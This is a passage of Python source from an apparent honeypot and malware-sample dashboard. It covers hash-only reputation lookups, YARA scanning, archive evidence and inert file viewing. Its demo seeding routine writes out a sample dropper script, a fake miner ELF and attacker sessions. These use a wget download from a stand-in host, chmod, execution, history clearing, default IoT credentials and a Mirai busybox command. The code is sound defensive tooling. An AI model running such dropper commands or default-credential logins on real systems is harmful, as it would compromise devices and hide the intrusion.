                        "yara_scanned_at": y.get("scanned_at"), "yara_rules_fingerprint": y.get("rules_fingerprint", "")})
        return {"samples": out, "total": total}

    @staticmethod
    def malwarebazaar_test(api_key: str) -> dict:
        """Validate a configured API key with a hash-only lookup of a known public sample."""
        return malwarebazaar_lookup(MALWAREBAZAAR_TEST_HASH, api_key, timeout=8)

    def sample(self, sha: str, scan_yara: bool = True) -> dict | None:
        sha = str(sha).lower()
        if not HEX64.match(sha):
            return None
        with self.lock:
            r = self.db.execute("SELECT first_seen, last_seen, seen, ips, urls, names, analysis, stored FROM samples WHERE sha256=?",
                                (sha,)).fetchone()
            sess = self.db.execute("SELECT id, ip, start FROM sessions WHERE files LIKE ? ORDER BY start DESC LIMIT 20",
                                   (f"%{sha}%",)).fetchall()
        if not r:
            return None
        first, last, seen, ips, urls, names, an, stored = r
        a = json.loads(an or "{}")
        if stored:
            a.update(self._closer_look(sha, a.get("kind"), scan_yara=scan_yara))
        # Optional external reputation: submit the SHA-256 only, never the sample bytes.
        settings = getattr(self.nm, "settings", {})
        dns_cfg = settings.get("dns", {}) if isinstance(settings, dict) else {}
        # MalwareBazaar and ThreatFox share the abuse.ch Auth-Key configured in Settings > API Keys.
        mb_key = str(dns_cfg.get("abuse_key") or "").strip() if isinstance(dns_cfg, dict) else ""
        cached_mb = a.get("malwarebazaar") if isinstance(a.get("malwarebazaar"), dict) else {}
        try:
            cached_at = float(cached_mb.get("queried_at") or 0)
        except (TypeError, ValueError):
            cached_at = 0
        mb_cache_ttl = 300 if cached_mb.get("status") == "error" else MALWAREBAZAAR_CACHE_TTL
        # Read-only report views (scan_yara False) only show the cached answer; they never call out or write.
        if mb_key and scan_yara and (time.time() - cached_at >= mb_cache_ttl or cached_mb.get("status") not in ("found", "not_found", "error")):
            cached_mb = malwarebazaar_lookup(sha, mb_key)
            a["malwarebazaar"] = cached_mb
            with self.lock:
                self.db.execute("UPDATE samples SET analysis=? WHERE sha256=?", (json.dumps(a), sha))
                self.db.commit()
        a["malwarebazaar"] = cached_mb or {"status": "not_configured"}
        before = a.get("score")
        apply_reputation(a)
        if scan_yara and stored and a.get("score") != before and cached_mb.get("status") == "found":
            with self.lock:                                 # so the file list shows the same score
                row = self.db.execute("SELECT analysis FROM samples WHERE sha256=?", (sha,)).fetchone()
                if row:
                    saved = apply_reputation({**json.loads(row[0] or "{}"), "malwarebazaar": cached_mb})
                    self.db.execute("UPDATE samples SET analysis=? WHERE sha256=?", (json.dumps(saved), sha))
                    self.db.commit()
        ghidra = getattr(self.nm, "ghidra", None)
        a["ghidra"] = ghidra.evidence(sha) if ghidra is not None else None
        if isinstance(a.get("archive"), dict):              # members kept as samples of their own can be opened
            for m in a["archive"].get("members") or []:
                m["in_store"] = bool(m.get("size")) and self.sample_exists(m.get("sha256"))
        for p in a.get("from_archives") or []:
            if isinstance(p, dict):
                with self.lock:
                    r2 = self.db.execute("SELECT type FROM samples WHERE sha256=?", (str(p.get("sha256") or ""),)).fetchone()
                p["type"], p["in_store"] = (r2[0], True) if r2 else ("", False)
        urls = json.loads(urls or "[]")
        return {**a, "first_seen": first, "last_seen": last, "seen": seen, "ips": json.loads(ips or "[]"),
                "urls": [{"value": u, "defanged": defang(u)} for u in urls], "names": json.loads(names or "[]"),
                "stored": bool(stored), "sessions": [{"id": i, "ip": ip, "start": t} for i, ip, t in sess],
                "vt_link": f"https://www.virustotal.com/gui/file/{sha}"}

    def sample_evidence(self, sha: str, scan_yara: bool = True) -> dict | None:
        """Full sample-centered evidence pack for AI: static/YARA results, all linked sessions and runtime telemetry."""
        sha = str(sha or "").lower()
        if not HEX64.fullmatch(sha):
            return None
        sample = self.sample(sha, scan_yara=scan_yara)
        if not sample:
            return None
        with self.lock:
            rows = self.db.execute(
                "SELECT id FROM sessions WHERE files LIKE ? ORDER BY start DESC",
                (f"%{sha}%",)).fetchall()
        sessions = []
        for (sid,) in rows:
            record = self.session(sid)
            if record:
                sessions.append(record)
        runtime = []
        telemetry = getattr(self.nm, "runtime_telemetry", None)
        if telemetry:
            try:
                runtime = telemetry.events_for_sample(sha, limit=None)
            except Exception:
                log.debug("runtime sample evidence unavailable", exc_info=True)
        related_campaigns = []
        try:
            related_campaigns = [
                row for row in self.campaigns(2160).get("campaigns", [])
                if sha in (row.get("sample_hashes") or [])
            ]
        except Exception:
            log.debug("sample campaign evidence unavailable", exc_info=True)
        # An archive's evidence includes the files inside it (with their YARA and Ghidra results), and a file that
        # came out of an archive or script carries what is known about where it came from.
        members = []
        archive = sample.get("archive") if isinstance(sample.get("archive"), dict) else {}
        order = sorted((m for m in archive.get("members") or [] if m.get("in_store")),
                       key=lambda m: (m.get("kind") not in ("elf", "pe"), -int(m.get("score") or 0)))
        for m in order[:ARCHIVE_EVIDENCE_MEMBERS]:
            child = self.sample(m["sha256"], scan_yara=False)
            if child:
                child = {k: v for k, v in child.items() if k not in ("strings", "sessions", "vt_link")}
                members.append({"path": m.get("path"), **child})
        parents = []
        for p in sample.get("from_archives") or []:
            if isinstance(p, dict) and p.get("in_store"):
                parent = self.sample(str(p.get("sha256")), scan_yara=False) or {}
                parents.append({"path": p.get("path"), "sha256": p.get("sha256"), "type": parent.get("type"),
                                "names": parent.get("names"), "urls": parent.get("urls"),
                                "deobfuscation": {k: v for k, v in (parent.get("deobfuscation") or {}).items()
                                                  if k in ("techniques", "downloads", "arch_binaries")},
                                "archive_notes": (parent.get("archive") or {}).get("notes")})
        return {"sample": sample, "session_records": sessions, "session_count": len(sessions),
                "runtime_events": runtime, "related_campaigns": related_campaigns,
                "archive_members": members, "came_from": parents[:5]}

    def _closer_look(self, sha: str, kind, scan_yara: bool = True) -> dict:
        """Extra read-only detail worked out from the stored file each time it is opened, so it also covers files
        captured before this existed: decoded hidden content for scripts, header structure for Linux programs."""
        out: dict = {}
        try:
            data = (self.dir / sha).read_bytes()[:MAX_SAMPLE]
            # Re-run the bounded static parser when an older captured sample is opened. This upgrades
            # records created before newer IOC/family rules without executing or changing the file.
            with self.lock:
                row = self.db.execute("SELECT analysis FROM samples WHERE sha256=?", (sha,)).fetchone()
            previous = json.loads(row[0] or "{}") if row else {}
            analysis = analyze_sample(data)
            cached = previous.get("yara") if isinstance(previous.get("yara"), dict) else {}
            if cached:
                analysis["yara"] = cached
            if isinstance(previous.get("malwarebazaar"), dict):
                analysis["malwarebazaar"] = previous["malwarebazaar"]
                apply_reputation(analysis)
            if isinstance(previous.get("from_archives"), list):
                analysis["from_archives"] = previous["from_archives"]
            if kind == "elf":
                out["elf"] = staticlook.elf_details(data)
            elif kind in ("script", "text", "web"):
                out["decoded"] = decoded_view(data[:400_000].decode("latin-1", "replace"))
            status = self.yara.status()
            fingerprint = status.get("fingerprint", "")
            if cached.get("rules_fingerprint") == fingerprint and cached.get("scan_status") in ("complete", "partial", "no_rules", "unavailable"):
                out["yara"] = cached
            elif scan_yara:
                y = self._scan_yara(data)
                analysis["yara"] = y
                out["yara"] = y
            else:
                # Reports are read-only: show the stored result, clearly marked stale/pending,
                # instead of silently triggering a scan and writing to the sample database.
                out["yara"] = {**cached, "scan_status": cached.get("scan_status", "pending"),
                               "report_note": "Cached result only; fresh YARA analysis was not started."}
            # Persist refreshed static findings and the current YARA result together.
            with self.lock:
                self.db.execute("UPDATE samples SET analysis=? WHERE sha256=?", (json.dumps(analysis), sha))
                self.db.commit()
            out.update({k: v for k, v in analysis.items() if k not in ("yara", "malwarebazaar")})
        except Exception:
            log.debug("closer look at a sample failed", exc_info=True)
        return out

    def sample_content(self, sha: str, offset: int = 0, mode: str = "auto") -> dict | None:
        """One page of a stored file for reading in the dashboard: text for scripts and text files, a hex listing for
        everything else. The bytes are only read and re-encoded; nothing is run or parsed."""
        sha = str(sha).lower()
        if not HEX64.match(sha):
            return None
        with self.lock:
            r = self.db.execute("SELECT kind, size, stored FROM samples WHERE sha256=?", (sha,)).fetchone()
        if not r:
            return None
        kind, size, stored = r
        path = self.dir / sha
        try:
            size = path.stat().st_size if stored else size
            if not stored:
                raise OSError("not stored")
            mode = mode if mode in ("text", "hex") else ("text" if kind in ("script", "text", "web") else "hex")
            offset = max(0, min(int(offset), size))
            with open(path, "rb") as f:
                f.seek(offset)
                data = f.read(VIEW_TEXT if mode == "text" else VIEW_HEX)
        except (OSError, ValueError, TypeError):
            return {"sha256": sha, "stored": False, "size": size}
        if mode == "text" and offset + len(data) < size:        # end the page on a line break so no line or character is split
            cut = data.rfind(b"\n")
            if cut > len(data) // 2:
                data = data[:cut + 1]
        nxt = offset + len(data)
        return {"sha256": sha, "stored": True, "size": size, "mode": mode, "offset": offset,
                "next": nxt if nxt < size else None, "path": str(path),
                "text": inert_text(data) if mode == "text" else hexdump(data, offset)}

    # -------------------------------------------------------- demo
    def seed_demo(self):
        with self.lock:
            if not self.db.execute("SELECT COUNT(*) FROM sensors").fetchone()[0]:
                self.db.execute("INSERT INTO sensors (id, name, kind, key_hash, created, last_seen, last_ip, sessions, files) "
                                "VALUES ('demo0001','pi-cowrie','pi',?,?,?,?,2,2)",
                                (hashlib.sha256(secrets.token_bytes(16)).hexdigest(), time.time() - 5 * 86400, time.time() - 40,
                                 "10.20.30.4"))
                self.db.commit()
        with self.lock:
            if self.db.execute("SELECT COUNT(*) FROM sessions").fetchone()[0]:
                return
        now = time.time()
        script = (b"#!/bin/sh\ncd /tmp || cd /var/run\nwget http://203.0.113.50/bins/arm7 -O .x\nchmod +x .x\n./.x telnet.exploit\n"
                  b"rm -f .x\nhistory -c\n")
        elf = (b"\x7fELF\x01\x01\x01" + b"\x00" * 9 + b"\x02\x00\x28\x00" + b"\x00" * 44 +
               b"/bin/busybox\x00/dev/watchdog\x00stratum+tcp://pool.example.invalid:3333\x00" + b"\x00" * 64)
        ok1, s1 = self.add_sample(script, {"ip": "198.51.100.23", "url": "http://203.0.113.50/bins/sh", "name": "update.sh"}, quiet=True)
        ok2, s2 = self.add_sample(elf, {"ip": "198.51.100.23", "url": "http://203.0.113.50/bins/arm7", "name": ".x"}, quiet=True)
        self.add_session({"session": "demo0001", "sensor": "pi-cowrie", "ip": "198.51.100.23", "port": 22, "proto": "ssh",
                          "start": now - 3 * 3600, "end": now - 3 * 3600 + 74, "client": "SSH-2.0-Go",
                          "logins": [{"u": "root", "p": "root", "ok": False}, {"u": "root", "p": "123456", "ok": True}],
                          "commands": ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "cd /tmp; wget http://203.0.113.50/bins/sh -O update.sh",
                                       "chmod +x update.sh", "./update.sh", "crontab -l", "history -c"],
                          "files": [{"sha256": s1, "url": "http://203.0.113.50/bins/sh", "name": "update.sh"},
                                    {"sha256": s2, "url": "http://203.0.113.50/bins/arm7", "name": ".x"}] if ok1 and ok2 else []}, quiet=True)
        self.add_session({"session": "demo0002", "sensor": "pi-cowrie", "ip": "192.0.2.77", "port": 23, "proto": "telnet",
                          "start": now - 26 * 3600, "end": now - 26 * 3600 + 9, "client": "",
                          "logins": [{"u": "admin", "p": "admin", "ok": False}, {"u": "root", "p": "xc3511", "ok": True}],
                          "commands": ["enable", "system", "shell", "sh", "/bin/busybox MIRAI"], "files": []}, quiet=True)
        import demo_samples                  # dropper script, archive and a Ghidra result for the ARM file
        demo_samples.seed(self.nm, s2 if ok2 else "")
